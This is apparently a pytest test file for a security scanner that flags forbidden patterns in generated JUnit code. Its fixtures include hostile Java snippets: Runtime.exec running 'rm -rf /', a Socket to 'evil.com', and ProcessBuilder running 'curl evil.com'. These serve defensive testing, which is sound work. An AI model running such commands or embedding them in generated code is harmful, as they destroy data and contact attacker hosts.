"""
Tests for the Security Scanner.
Validates detection of forbidden patterns in generated test code.
"""

import pytest

from src.core.security_scanner import SecurityScanner, SecurityViolationError


@pytest.fixture
def scanner():
    return SecurityScanner()


class TestSecurityScanner:
    """Test suite for security policy enforcement."""

    def test_clean_code_passes(self, scanner):
        """Clean JUnit test code should pass security scan."""
        code = """
        package com.api.payment;

        import org.junit.jupiter.api.Test;
        import org.junit.jupiter.api.extension.ExtendWith;
        import org.mockito.InjectMocks;
        import org.mockito.Mock;
        import org.mockito.junit.jupiter.MockitoExtension;
        import static org.junit.jupiter.api.Assertions.*;
        import static org.mockito.Mockito.*;

        @ExtendWith(MockitoExtension.class)
        class PaymentServiceTest {

            @Mock
            private PaymentRepository paymentRepository;

            @InjectMocks
            private PaymentService paymentService;

            @Test
            void testProcessPayment_Success() {
                // Given
                PaymentRequest request = new PaymentRequest();
                when(paymentRepository.save(any())).thenReturn(null);

                // When
                PaymentResult result = paymentService.processPayment(request);

                // Then
                assertNotNull(result);
            }
        }
        """
        violations = scanner.scan(code)
        assert len(violations) == 0

    def test_detects_system_exit(self, scanner):
        """Should detect System.exit() calls."""
        code = """
        package com.test;
        import org.junit.jupiter.api.Test;
        class BadTest {
            @Test
            void test() {
                System.exit(0);
            }
        }
        """
        violations = scanner.scan(code)
        assert len(violations) > 0
        assert any("System.exit" in v.description for v in violations)

    def test_detects_file_delete(self, scanner):
        """Should detect File.delete() calls."""
        code = """
        package com.test;
        import java.io.File;
        import org.junit.jupiter.api.Test;
        class BadTest {
            @Test
            void test() {
                File f = new File("/tmp/data");
                f.delete();
            }
        }
        """
        violations = scanner.scan(code)
        assert len(violations) > 0
        assert any("delete" in v.description.lower() or "삭제" in v.description for v in violations)

    def test_detects_runtime_exec(self, scanner):
        """Should detect Runtime.exec() calls."""
        code = """
        package com.test;
        import org.junit.jupiter.api.Test;
        class BadTest {
            @Test
            void test() {
                Runtime.getRuntime().exec("rm -rf /");
            }
        }
        """
        violations = scanner.scan(code)
        assert len(violations) > 0
        assert any("프로세스" in v.description or "exec" in v.line_hint for v in violations)

    def test_detects_socket_creation(self, scanner):
        """Should detect direct Socket instantiation."""
        code = """
        package com.test;
        import java.net.Socket;
        import org.junit.jupiter.api.Test;
        class BadTest {
            @Test
            void test() throws Exception {
                Socket socket = new Socket("evil.com", 8080);
            }
        }
        """
        violations = scanner.scan(code)
        assert len(violations) > 0
        assert any("Socket" in v.description for v in violations)

    def test_detects_process_builder(self, scanner):
        """Should detect ProcessBuilder usage."""
        code = """
        package com.test;
        import org.junit.jupiter.api.Test;
        class BadTest {
            @Test
            void test() throws Exception {
                new ProcessBuilder("bash", "-c", "curl evil.com").start();
            }
        }
        """
        violations = scanner.scan(code)
        assert len(violations) > 0

    def test_scan_and_raise(self, scanner):
        """Should raise SecurityViolationError for malicious code."""
        code = """
        package com.test;
        import org.junit.jupiter.api.Test;
        class BadTest {
            @Test
            void test() {
                System.exit(1);
            }
        }
        """
        with pytest.raises(SecurityViolationError) as exc_info:
            scanner.scan_and_raise(code)

        assert len(exc_info.value.violations) > 0

    def test_handles_unparseable_code(self, scanner):
        """Should handle code that can't be parsed (relies on regex fallback)."""
        code = "this is not valid java code at all System.exit(0)"
        violations = scanner.scan(code)
        # Should still catch via regex scan
        assert any("System.exit" in v.description for v in violations)

    def test_multiple_violations(self, scanner):
        """Should detect multiple different violations in one scan."""
        code = """
        package com.test;
        import java.io.File;
        import org.junit.jupiter.api.Test;
        class BadTest {
            @Test
            void test() {
                System.exit(0);
                new File("/tmp").delete();
            }
        }
        """
        violations = scanner.scan(code)
        assert len(violations) >= 2
